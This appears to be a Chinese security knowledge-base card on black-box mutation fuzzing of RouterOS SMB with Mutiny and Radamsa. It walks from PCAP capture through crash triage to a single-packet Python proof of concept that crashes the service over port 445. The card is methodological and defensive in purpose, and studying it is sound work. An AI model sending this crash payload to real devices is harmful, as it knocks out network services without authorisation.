---
id: code-analysis-dynamic-fuzzing-mutiny-radamsa-network-pcap-mutation-workflow
title: Mutiny + Radamsa 网络服务黑盒变种模糊测试流程：抓正常 PCAP 作模板 → mutiny_prep 生成 .fuzzer → 重放变异 → backtrace.log 与末包定位崩溃 → 单包 Python 复现
type: scenario
domain: code-analysis
path: code-analysis/dynamic/fuzzing
technique: mutiny-radamsa-network-pcap-mutation-fuzzing
tags:
- fuzzing
- mutation
- radamsa
- mutiny
- network
- pcap
- smb
- crash
- triage
- methodology
cve: []
severity: low
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1347
  verified_at: '2026-12-17T06:03:47+08:00'
  notes: 已对照原文全文与图 10-27 核对：Mutiny+Radamsa 变异模糊流程、mutiny_prep.py（445/56672）生成 .fuzzer（failureThreshold 3、failureTimeout 1、receiveTimeout 1.0、proto tcp、port 445、shouldPerformTestRun 1）、mutiny.py -s 0.5 --logAll 重放、Connection refused 触发 LogLastAndHaltException、/rw/logs/backtrace.log（signal=11 eip=0x8050207）、Wireshark 末包 Session request（长度 32、Illegal NetBIOS name）、Export Packet Bytes、pkill smb && /nova/bin/smb、gdbserver --attach 192.168.0.66:12345 及 GDB/PEDA 调试衔接均一致；原文未涉及具体软件版本，未设 versions。dedup verdict=new（候选为其他 fuzz 方法/协议建模卡，非同流程）。PoC 按原文命令与报文整理，未实测。
url: /docs/code-analysis/dynamic/fuzzing/code-analysis-dynamic-fuzzing-mutiny-radamsa-network-pcap-mutation-workflow/
draft: false
kb_aliases:
- Mutiny fuzzer 使用
- Radamsa 网络协议变异
- mutiny_prep.py .fuzzer
- 黑盒网络服务模糊测试
- PCAP 模板 变异重放
- mutiny.py logAll
---

## 一句话结论

面对没有协议文档/没有源码的专有网络服务（如 RouterOS 的 SMB），可以走"黑盒变种模糊测试"：用 Wireshark 抓一条正常请求 PCAP 作种子，`mutiny_prep.py` 生成 `.fuzzer` 模板，`mutiny.py` 让 Radamsa 逐轮变异并重放到目标端口；服务崩溃后靠"连接被拒"终止、`/rw/logs/backtrace.log` 和 Wireshark 最后一个畸形包定位崩溃点，再从末包导出原始字节写成单包 Python socket 脚本做最小复现。

## 原理

- **Mutiny**（Cisco Talos）是基于变异的网络协议模糊器：把一段合法流量样本交给 Radamsa 反复随机变异后重放，不需协议知识；`mutiny_prep.py <pcap>` 把一个 pcap（按 445/56672 端口选择）转成 `.fuzzer` 文本模板（`outbound fuzz '...'` 十六进制串、failureThreshold、receiveTimeout、port、proto tcp 等），`mutiny.py -s <间隔> --logAll <fuzzer> <HOST>` 逐轮 `Fuzzing with seed N / Sent N byte packet / Logging run number N`。
- **为什么有效**：畸形长度、非法名字、超长字符串等变异会打到程序未预期的分支；服务端崩溃后 Mutiny 的下一次连接会被拒绝（`Connection refused`）并抛 `LogLastAndHaltException` 停住，这个"连接拒绝"本身就成了免费的崩溃监视器。
- **模板裁剪技巧**：样本若包含大量不会改变路径的字段（如 SMB Negotiate 里十几条方言），变异大多浪费；手工裁剪成 1~2 个方言后 Radamsa 的突变更有意义、覆盖的请求类型更多。
- **崩溃取证**：RouterOS 可开启所有日志（critical/error/info/warning → disk），崩溃会在 `/rw/logs/backtrace.log` 留下 signal、寄存器、maps、stack 与 backtrace；同时 Wireshark 的最后一个包（本例："Session request ... Illegal NetBIOS name"）给出触发的协议层与原始字节。
- **复现闭环**：从 Wireshark 导出该包原始字节（Export Packet Bytes），去掉外层（NetBIOS 以下不关心）写成单包 Python `socket.connect((ip,445)); send(payload)`；`pkill smb && /nova/bin/smb` 重启服务前手动跑二进制能看到实时输出与 Segmentation fault；再配 gdbserver 远程 attach 做进一步动态调试。
- 该流程是"方法学"层面的可复用手法：适用于任何暴露在网络上、协议无文档、能在虚拟机/固件中重放的专有服务。

## 触发条件

- 目标服务能在可控环境（虚拟机/样机）里重放并重启（RouterOS CHR 镜像 + SMB 启用）。
- 能抓到一条正常业务的完整请求（如 `smbclient -L //<ip>` 触发的 Negotiate Protocol Request）。
- 能观察/收集崩溃信号：服务重起后连接拒绝、日志中的 backtrace、或重启进程的终端输出。
- 有对应二进制样本与（可选）gdbserver 等调试手段以进入下一阶段 triage。

## 利用步骤

1. 准备环境：克隆 Mutiny（含 radamsa-0.3 编译），确认目标服务可重启（`pkill smb && /nova/bin/smb`）；RouterOS 上启用全量日志到 disk，必要时越狱拿 devel shell。
2. 抓样本：Wireshark 抓 `smbclient -L //<ip>` 的 Negotiate Protocol Request，导出该请求为 `negotiate_protocol_request.pcap`（File → Export Specified Packets → Selected packet → pcap）。
3. 生成模板：`./mutiny_prep.py negotiate_protocol_request.pcap`（端口 445、tcp、failureThreshold 3、failureTimeout 1、receiveTimeout 1.0、shouldPerformTestRun 1）；检查生成 `negotiate_protocol_request-0.fuzzer`，必要时把方言列表裁成 1~2 条。
4. 跑模糊：`./mutiny.py -s 0.5 --logAll negotiate_protocol_request-0.fuzzer <target>`（可用 `-r1500` 从第 1500 轮续跑）；同时 Wireshark 全程记录。
5. 崩溃判定：Mutiny 输出 `Connection refused` → `Received LogLastAndHaltException, logging last run and halting`；目标终端见 `Segmentation fault`，`cat /rw/logs/backtrace.log` 见 signal 11、eip、寄存器/栈/backtrace。
6. 定位触发包：Wireshark 找最后发往目标的畸形包（本例 NetBIOS Session request、长度 32、Called name "Illegal NetBIOS name"）。
7. 最小复现：导出末包原始字节，写单包 Python socket 脚本（可先做长度枚举 64/250/1000/4000/16000/65500 观察寄存器/崩溃指令差异），确认单请求即可稳定崩溃。
8. 进入动态分析：gdbserver 附加进程、GDB（PEDA）`target remote`，`b read`/`b recv` 找读缓冲，结合 Wireshark 字段与断点/观察点定位解析函数（本例 `sub_806b11c` → `sub_8054607` parse_names 越界拷贝）。

## PoC

```text
# 1) 抓样本并生成 .fuzzer
./mutiny_prep.py negotiate_protocol_request.pcap     # -> negotiate_protocol_request-0.fuzzer

# 2) 变异重放（每包间隔 0.5s，记录所有请求）
./mutiny.py -s 0.5 --logAll negotiate_protocol_request-0.fuzzer 192.168.0.66

# 3) 崩溃后查看
cat /rw/logs/backtrace.log
# signal=11 eip=0x8050207 ...（寄存器/栈/backtrace）
```

```python
# 单包最小复现（按导出末包字节构造；NetBIOS 会话请求头 + 载荷）
import socket, struct
NETBIOS_SESSION_REQUEST = "\x81"
NETBIOS_SESSION_FLAGS = "\x00"
payload = "\xff" + "\x41" * 0xfa        # 例：250 字节 'A'
header = struct.pack("!ccH", NETBIOS_SESSION_REQUEST, NETBIOS_SESSION_FLAGS, len(payload))
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("192.168.0.66", 445)); s.send(header + payload); s.close()
```

## 变体与关联

- 模板中只 fuzz 部分字段（`mutiny_prep.py` 交互可指定范围）；含校验和的协议需先处理校验和否则覆盖差。
- 可配合 gdbserver/GDB-PEDA 做崩溃 triage（`vmmap`、pattern、checksec）。
- 关联：其它协议建模 fuzz 卡（`code-analysis-dynamic-fuzzing-peach-dns-protocol-pit-modeling`、`code-analysis-dynamic-fuzzing-boofuzz-stateful-path-callback-session-variables`）；本案结果转利用见 `binary-pwn-stack-routeros-smb-cve-2018-7445-mprotect-heap-shellcode`（同一批工单）。

## 检测与防御

- 本卡为漏洞挖掘方法学，防御视角：对暴露的专有网络服务启用崩溃日志与进程重启策略、服务最小化部署（RouterOS SMB 默认关闭即大幅缩小面）、在边界限制 139/445 等管理端口；对异常畸形报文做 IDS 规则。
- 检测（防守方）：同一来源在短时间向 445 等端口发送大量畸形/随机长度报文；服务进程反复 SIGSEGV 重启。
